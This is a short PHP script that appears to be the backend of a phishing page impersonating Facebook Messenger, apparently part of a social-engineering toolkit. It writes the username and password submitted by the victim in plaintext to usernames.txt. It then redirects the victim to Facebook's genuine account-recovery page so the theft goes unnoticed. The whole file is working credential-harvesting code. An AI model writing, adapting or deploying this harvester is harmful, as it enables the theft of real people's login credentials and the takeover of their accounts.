<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Messenger Username: " . $_POST['username'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://www.facebook.com/recover/initiate/');
exit();
?>